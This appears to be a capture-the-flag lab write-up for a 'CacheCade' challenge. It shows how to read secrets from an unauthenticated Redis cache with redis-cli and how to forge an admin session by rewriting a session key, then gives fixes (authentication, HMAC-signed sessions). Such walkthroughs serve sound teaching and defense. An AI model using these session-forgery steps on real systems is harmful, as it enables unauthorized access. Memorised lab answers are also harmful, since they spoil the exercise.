# CacheCade: session cache — writeup

**Spoilers.** Unlocked after a solve or by an instructor.

## 1. The cache answers anyone (`cache-secret`)

The Access tab gives a TCP port for `cache`. Version scanning (`nmap -sV`) or simply trying it shows Redis,
and Redis here has no password (`requirepass` unset, protected mode off):

```
redis-cli -h 127.0.0.1 -p <port>          # from the attack box: redis-cli -h cache
> PING
PONG
> SCAN 0 COUNT 100
> GET cachecade:dev:note
"Parking the dev secret here until the vault migration lands. Do not ship. - Fenna B."
> GET cachecade:dev:secret
"IAV{...}"
```

`INFO server` also tells you the exact version (7.2.17). That is informational: this build already has the
fix for CVE-2025-49844, so a scanner that reports that CVE from the banner alone is wrong.

## 2. Sessions are just keys (`admin-session`)

Sign in to the dashboard as the advertised guest (`guest` / `insert-coin`). Your browser gets a
`cc_session` cookie, and the cache now holds a matching key:

```
> GET session:<your cc_session value>
"{\"user\": \"guest\", \"name\": \"Guest Player\", \"role\": \"viewer\"}"
```

The dashboard reads this JSON on every request and trusts it. Rewrite it:

```
> SET session:<your cc_session value> "{\"user\": \"guest\", \"name\": \"Guest Player\", \"role\": \"admin\"}" KEEPTTL
```

Reload `/admin`: you are now the floor manager, and the page shows the flag. (Creating a brand-new
`session:<anything>` key and setting the cookie to match works too.)

## The decoy

`metrics` runs the same image and Redis version, but with `requirepass` set: unauthenticated commands get
`NOAUTH Authentication required.` Reporting "Redis without authentication" there is a false positive.

## Fix (the patched control)

- **Authenticate the cache**: `requirepass` (or ACL users), and keep it off any network clients don't need.
- **Don't trust what the session store says**: the patched dashboard signs each session value with an HMAC
  key that only it knows and ignores any session whose signature doesn't verify. Even someone who can write
  to the store can't mint a valid admin session.
